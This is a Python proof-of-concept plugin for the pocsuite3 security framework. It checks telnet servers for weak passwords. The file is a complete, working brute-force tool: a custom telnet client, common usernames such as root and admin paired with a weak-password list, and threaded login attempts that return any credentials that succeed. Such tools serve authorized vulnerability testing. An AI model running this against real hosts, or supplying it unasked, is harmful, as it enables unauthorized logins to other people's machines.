"""
If you have issues about development, please read:
https://github.com/knownsec/pocsuite3/blob/master/docs/CODING.md
for more about information, plz visit https://pocsuite.org
"""
import itertools
import queue
import socket
import time

from pocsuite3.api import POCBase, Output, register_poc, logger, POC_CATEGORY, VUL_TYPE
from pocsuite3.lib.core.data import paths
from pocsuite3.lib.core.threads import run_threads


class TelnetClient:
    """Small socket based telnet client (replacement for removed telnetlib)."""

    IAC = 0xff
    DONT = 0xfe
    DO = 0xfd
    WONT = 0xfc
    WILL = 0xfb
    SB = 0xfa
    SE = 0xf0

    _NORMAL = 0
    _IAC_SEEN = 1
    _OPTION = 2
    _SB_DATA = 3
    _SB_IAC = 4

    def __init__(self):
        self.sock = None
        self._state = self._NORMAL
        self._command = None
        self._buffer = b''

    def open(self, host, port, timeout=6):
        self.sock = socket.create_connection((host, int(port)), timeout=timeout)

    def _process(self, data):
        """Strip telnet IAC sequences from data and refuse option negotiation."""
        out = bytearray()
        reply = bytearray()
        for byte in data:
            state = self._state
            if state == self._NORMAL:
                if byte == self.IAC:
                    self._state = self._IAC_SEEN
                else:
                    out.append(byte)
            elif state == self._IAC_SEEN:
                if byte == self.IAC:
                    out.append(byte)
                    self._state = self._NORMAL
                elif byte in (self.DO, self.DONT, self.WILL, self.WONT):
                    self._command = byte
                    self._state = self._OPTION
                elif byte == self.SB:
                    self._state = self._SB_DATA
                else:
                    self._state = self._NORMAL
            elif state == self._OPTION:
                if self._command == self.DO:
                    reply.extend((self.IAC, self.WONT, byte))
                elif self._command == self.WILL:
                    reply.extend((self.IAC, self.DONT, byte))
                self._state = self._NORMAL
            elif state == self._SB_DATA:
                if byte == self.IAC:
                    self._state = self._SB_IAC
            elif state == self._SB_IAC:
                self._state = self._NORMAL if byte == self.SE else self._SB_DATA
        if reply and self.sock:
            self.sock.sendall(bytes(reply))
        return bytes(out)

    def _recv(self, timeout):
        self.sock.settimeout(max(timeout, 0))
        try:
            chunk = self.sock.recv(1024)
        except socket.timeout:
            return b''
        if not chunk:
            raise EOFError('telnet connection closed')
        return self._process(chunk)

    def _recv_until(self, expected, timeout):
        deadline = time.monotonic() + timeout
        buf = self._buffer
        self._buffer = b''
        while expected is None or expected not in buf:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            try:
                chunk = self._recv(remaining)
            except EOFError:
                break
            buf += chunk
        if expected is not None:
            index = buf.find(expected)
            if index != -1:
                end = index + len(expected)
                self._buffer = buf[end:]
                return buf[:end]
        return buf

    def read_until(self, expected, timeout=3):
        return self._recv_until(expected, timeout)

    def write(self, data):
        iac = bytes((self.IAC,))
        if iac in data:
            data = data.replace(iac, iac * 2)
        self.sock.sendall(data)

    @staticmethod
    def _find_pattern(buf, patterns):
        for index, pattern in enumerate(patterns):
            pos = buf.find(pattern)
            if pos != -1:
                return index, pattern, pos
        return None

    def expect(self, patterns, timeout=3):
        deadline = time.monotonic() + timeout
        buf = self._buffer
        self._buffer = b''
        while True:
            match = self._find_pattern(buf, patterns)
            if match:
                index, pattern, pos = match
                end = pos + len(pattern)
                self._buffer = buf[end:]
                return index, pattern, buf[:end]
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            try:
                chunk = self._recv(remaining)
            except EOFError:
                break
            buf += chunk
        return -1, None, buf

    def close(self):
        if self.sock:
            self.sock.close()
            self.sock = None


class DemoPOC(POCBase):
    vulID = '89687'
    version = '3'
    author = ['seebug']
    vulDate = '2018-09-19'
    createDate = '2018-09-19'
    updateDate = '2018-09-19'
    references = ['https://www.seebug.org/vuldb/ssvid-89687']
    name = 'Telnet 弱密码'
    appPowerLink = ''
    appName = 'telnet'
    appVersion = 'All'
    vulType = VUL_TYPE.WEAK_PASSWORD
    desc = '''telnet 存在弱密码，导致攻击者可登录主机进行恶意操作'''
    samples = ['']
    category = POC_CATEGORY.TOOLS.CRACK
    protocol = POC_CATEGORY.PROTOCOL.TELNET

    def _verify(self):
        result = {}
        host = self.getg_option("rhost")
        port = self.getg_option("rport") or 23

        telnet_burst(host, port)
        if not result_queue.empty():
            username, password = result_queue.get()
            result['VerifyInfo'] = {}
            result['VerifyInfo']['URL'] = self.url
            result['VerifyInfo']['Username'] = username
            result['VerifyInfo']['Password'] = password
        return self.parse_attack(result)

    def _attack(self):
        return self._verify()

    def parse_attack(self, result):
        output = Output(self)

        if result:
            output.success(result)
        else:
            output.fail('target is not vulnerable')

        return output


task_queue = queue.Queue()
result_queue = queue.Queue()


def get_word_list():
    common_username = ('Administrator', 'administrator', 'telnet',
                       'test', 'root', 'guest', 'admin', 'daemon', 'user')
    with open(paths.WEAK_PASS) as f:
        passwords = [line.strip() for line in f]
    return itertools.product(common_username, passwords)


def port_check(host, port=23):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        return s.connect_ex((host, int(port))) == 0
    finally:
        s.close()


def telnet_login(host, port, username, password):
    ret = False
    key = [b'>', b'Login', b'login']
    tn = None
    try:
        for wrap in [b'\n', b'\r\n']:
            tn = TelnetClient()
            tn.open(host, port, timeout=6)
            tn.read_until(b'login: ', timeout=3)
            tn.write(username.encode() + wrap)
            if password:
                tn.read_until(b'password: ', timeout=3)
                tn.write(password.encode() + wrap)
            tmp = tn.expect(key, timeout=3)
            if b'>' in tmp[2]:
                ret = True
                break
    except Exception:
        pass
    finally:
        if tn:
            tn.close()
    return ret


def task_init(host, port):
    tmp = set()
    for username, password in get_word_list():
        if username not in tmp:
            task_queue.put((host, port, username.strip(), ''))
            tmp.add(username)
        task_queue.put((host, port, username.strip(), password.strip()))


def task_thread():
    while not task_queue.empty():
        host, port, username, password = task_queue.get()
        logger.info('try burst {}:{} use username:{} password:{}'.format(
            host, port, username, password))
        if telnet_login(host, port, username, password):
            with task_queue.mutex:
                task_queue.queue.clear()
            result_queue.put((username, password))


def telnet_burst(host, port):
    if not port_check(host, port):
        return

    try:
        task_init(host, port)
        run_threads(1, task_thread)
    except Exception:
        pass


register_poc(DemoPOC)
